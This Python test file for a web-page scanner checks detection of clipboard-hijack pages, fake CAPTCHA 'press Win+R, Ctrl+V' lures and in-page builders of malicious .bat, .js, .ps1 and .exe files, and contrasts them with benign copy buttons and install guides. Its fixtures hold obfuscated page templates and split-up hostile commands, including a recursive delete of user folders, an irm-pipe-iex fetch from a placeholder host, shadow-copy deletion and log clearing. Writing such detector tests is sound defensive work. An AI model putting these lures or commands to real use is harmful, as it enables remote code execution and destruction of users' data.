# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Web pages that put a harmful command on the clipboard or build a harmful file, and the ordinary pages that look like them: install
guides, code samples with a copy button, tools that save what you made. The pages are rated in memory only. They are never opened, their
addresses cannot exist, and '~~' splits their telling words."""
import base64
import os
import struct
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import engine as E
import webcode as W
from tests.test_file_techniques import rate, why
from tests.test_running_code import plain

HARM = plain('power~~shell -NoP -c "Rem~~ove-Item -Path C:\\Us~~ers -Rec~~urse -Force"')
FINE = plain('power~~shell -NoP -c "Get-ChildItem -Path C:\\Data -Rec~~urse"')
FETCH = plain('power~~shell -c "i~~rm https://h.invalid/a | i~~ex"')
ACT = 'folders of all users'
COPY, AT, URL = plain('navigator.clip~~board.write~~Text('), plain('at~~ob('), plain('URL.createObject~~URL(')


def b64(t):
    return base64.b64encode(t if isinstance(t, bytes) else t.encode()).decode()


def js(t):
    return "'" + t.replace('\\', '\\\\').replace("'", "\\'") + "'"


def page(code, text='<p>One moment</p>'):
    return f'<!DOCTYPE html><html><head><title>x</title></head><body>{text}<button onclick="go()">Next</button><script>\n{code}\n</script></body></html>'


def save(name, data):
    return f'var a=document.createElement("a");a.href={URL}new Blob([{data}]));a.down' + f'load="{name}";a.click();'


COPIED = {
    'base64': lambda t: page('function go(){' + COPY + AT + '"' + b64(t) + '"))}'),
    'base64 in a name': lambda t: page('const c="' + b64(t) + '";function go(){' + COPY + AT + 'c))}'),
    'backwards': lambda t: page('const c=' + js(t[::-1]) + '.split("").reverse().join("");function go(){' + COPY + 'c)}'),
    'in an attribute': lambda t: page('function go(){' + COPY + AT + 'document.body.dataset.c))}', f'<div data-c="{b64(t)}"></div>'),
    'in an element': lambda t: page('function go(){' + COPY + AT + 'document.getElementById("d").textContent))}', f'<div id="d" hidden> {b64(t)} </div>'),
    'with the old command': lambda t: page('function go(){x.value=' + AT + '"' + b64(t) + '");x.select();document.exec' + 'Command("copy")}'),
    'code hidden as a whole': lambda t: page('ev' + 'al(' + AT + '"' + b64('function go(){' + COPY + js(t) + ')}') + '"))'),
    'in a button': lambda t: page('', '<a onclick="' + (COPY + AT + "'" + b64(t) + "'))") + '">Verify</a>'),
}
SAVED = {
    'bat': lambda t: page(save('invoice.bat', AT + '"' + b64('@echo off\r\n' + t) + '")')),
    'js': lambda t: page(save('invoice.js', AT + '"' + b64(plain('new ActiveXOb~~ject("WScr~~ipt.Sh~~ell").R~~un(') + js(t) + ')') + '")')),
    'plain ps1': lambda t: page(save('invoice.ps1', js(t))),
    'link': lambda t: page('', f'<a download="invoice.cmd" href="data:application/octet-stream;base64,{b64(t)}">Invoice</a>'),
}


def told(r):
    return any(ACT in t for _, t, _ in r['reasons'])


def program():
    """The first bytes of a program and nothing to run in it."""
    return b'MZ' + bytes(58) + struct.pack('<I', 64) + b'PE\0\0' + struct.pack('<HHIIIHH', 0x14c, 0, 0, 0, 0, 224, 0x102) + bytes(600)


class Clipboard(unittest.TestCase):
    def test_a_hidden_command(self):
        for kind, f in COPIED.items():
            with self.subTest(kind):
                r = rate('a.html', f(HARM))
                self.assertTrue(told(r), why(r))
                self.assertTrue(any(t.startswith(W.HIDDEN) for _, t, _ in r['reasons']), why(r))
                self.assertIn(r['level'], ('high', 'critical'), why(r))

    def test_the_same_with_something_harmless(self):
        for kind, f in COPIED.items():
            with self.subTest(kind):
                r = rate('a.html', f(FINE))
                self.assertFalse(told(r) or any(t.startswith(W.HIDDEN) for _, t, _ in r['reasons']), why(r))

    def test_a_hidden_download(self):
        r = rate('a.html', COPIED['base64'](FETCH))
        self.assertNotEqual(r['level'], 'low', why(r))

    def test_a_picture_with_code(self):
        r = rate('a.svg', '<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[onclick=()=>' + COPY + AT + '"' + b64(HARM) + '"))]]></script></svg>')
        self.assertTrue(told(r), why(r))
        self.assertIn(r['level'], ('high', 'critical'))

    def test_a_fake_check(self):
        for text in ('<p>Verify you are human</p><ol><li>Press <b>Win</b> + <b>R</b></li><li><b>Ctrl</b> + <b>V</b></li></ol>',
                     '<h1>reCAPTCHA</h1><p>Windows + R, Ctrl + V</p>'):
            with self.subTest(text):
                r = rate('a.html', page('function go(){' + COPY + js(FETCH) + ')}', text))
                self.assertIn(W.HUMAN, [t for _, t, _ in r['reasons']])
                self.assertIn(r['level'], ('high', 'critical'), why(r))


class Downloads(unittest.TestCase):
    def test_a_script_built_in_the_page(self):
        for kind, f in SAVED.items():
            with self.subTest(kind):
                r = rate('a.html', f(HARM))
                self.assertTrue(told(r), why(r))
                self.assertIn(r['level'], ('high', 'critical'), why(r))

    def test_the_same_with_something_harmless(self):
        for kind, f in SAVED.items():
            with self.subTest(kind):
                r = rate('a.html', f(FINE))
                self.assertEqual(r['level'], 'low', why(r))

    def test_a_small_program_in_the_page(self):
        p = program()
        for kind, data in {'base64': AT + '"' + b64(p) + '")', 'numbers': 'new Uint8Array([' + ','.join(map(str, p)) + '])'}.items():
            with self.subTest(kind):
                r = rate('a.html', page(save('setup.exe', data)))
                self.assertIn(W.BUILT, [t for _, t, _ in r['reasons']], why(r))
                self.assertNotEqual(r['level'], 'low')
        r = rate('a.html', page('var x="' + b64(p) + '";'))               # nothing saves it
        self.assertNotIn(W.BUILT, [t for _, t, _ in r['reasons']])

    def test_data_that_only_starts_like_a_program(self):
        r = rate('a.html', page(save('data.bin', AT + '"' + b64(b'MZ' + bytes(range(48, 122)) * 9) + '")')))
        self.assertEqual(r['level'], 'low', why(r))


class Ordinary(unittest.TestCase):
    def test_pages_that_only_show_a_command(self):
        """An install guide, an article on ransomware, and a note for administrators were Medium or High by their text alone."""
        for text in ('<h1>Install</h1><pre><code>i~~wr https://h.invalid/install.ps1 -useb | i~~ex</code></pre>',
                     '<p>Add an exclusion for the store: <code>Add-Mp~~Preference -ExclusionPath C:\\store</code></p>',
                     '<article>The attackers run <code>vss~~admin delete shad~~ows /all /quiet</code> first.</article>',
                     '<p>Clear the log: <code>wev~~tutil cl System</code></p>'):
            with self.subTest(text):
                r = rate('a.html', page('var menu = 1;', text))
                self.assertEqual(r['level'], 'low', why(r))

    def test_the_same_command_when_somebody_is_to_run_it(self):
        text = '<pre><code>i~~wr https://h.invalid/a.ps1 -useb | i~~ex</code></pre>'
        for kind, t in {'keys to press': page('', text + '<p>Drücken Sie Windows + R, dann Strg + V</p>'),
                        'script host': page('new ActiveXOb~~ject("WScr~~ipt.Sh~~ell")', text), 'no page': text}.items():
            with self.subTest(kind):
                r = rate('a.html', t)
                self.assertNotEqual(r['level'], 'low', why(r))

    def test_copy_buttons_and_saved_files(self):
        for name, text in {
            'npm': page('b.onclick=()=>' + COPY + '"npm install left-pad")'),
            'encoded for the button': page('b.onclick=()=>' + COPY + AT + '"' + b64('npm install left-pad --save-dev && npm test') + '"))'),
            'any sample': page('b.onclick=()=>' + COPY + 'b.previousElementSibling.textContent)', '<pre>git clone https://h.invalid/a.git</pre>'),
            'table': page(save('table.csv', 'rows.join("\\n")')),
            'settings': page(save('settings.reg', '"Windows Registry Editor Version 5.00\\r\\n[HKEY_CURRENT_USER\\\\Software\\\\Demo]"')),
            'template': page(save('report.docx', AT + '"' + b64(b'PK\x03\x04' + bytes(200)) + '")')),
        }.items():
            with self.subTest(name):
                r = rate('a.html', text)
                self.assertEqual(r['level'], 'low', why(r))


class Limits(unittest.TestCase):
    def test_no_page_can_hold_it_up(self):
        for piece in ('<script>', '<script', ' onclick="', " onclick='a", '"a', ';base64,', '"' + 'A' * 40, 'data:,', '"data:a,b', 'download="a.b', 'new file(', 'saveas(a,',
                      '[1,', '1,', 'clipboard.write', 'javascript:', "'javascript:a", 'TVqQ', '"TVqQ' + 'A' * 70 + '"', '<a href=', 'cmd ', '"cmd /c a"+', 'Win+R human ', 'captcha '):
            for start in ('<html><script>clipboard.writeText(atob(x));a.download="a.bat";</script>', '<html><script>clipboard.write;atob;a.download="a.bat";'):
                with self.subTest(piece, start=start[-20:]):
                    text = start + piece * (300_000 // len(piece))
                    t = time.perf_counter()
                    W.analyze(E.new_result('a.html'), text, 'a.html', E.new_ctx(seconds=30))
                    self.assertLess(time.perf_counter() - t, 6)

    def test_damaged_pages(self):
        whole = [f(HARM) for f in (*COPIED.values(), *SAVED.values())]
        for text in whole:
            for cut in range(0, len(text), max(len(text) // 40, 1)):
                rate('a.html', text[:cut])
                rate('a.html', text[cut:])


if __name__ == '__main__':
    unittest.main()
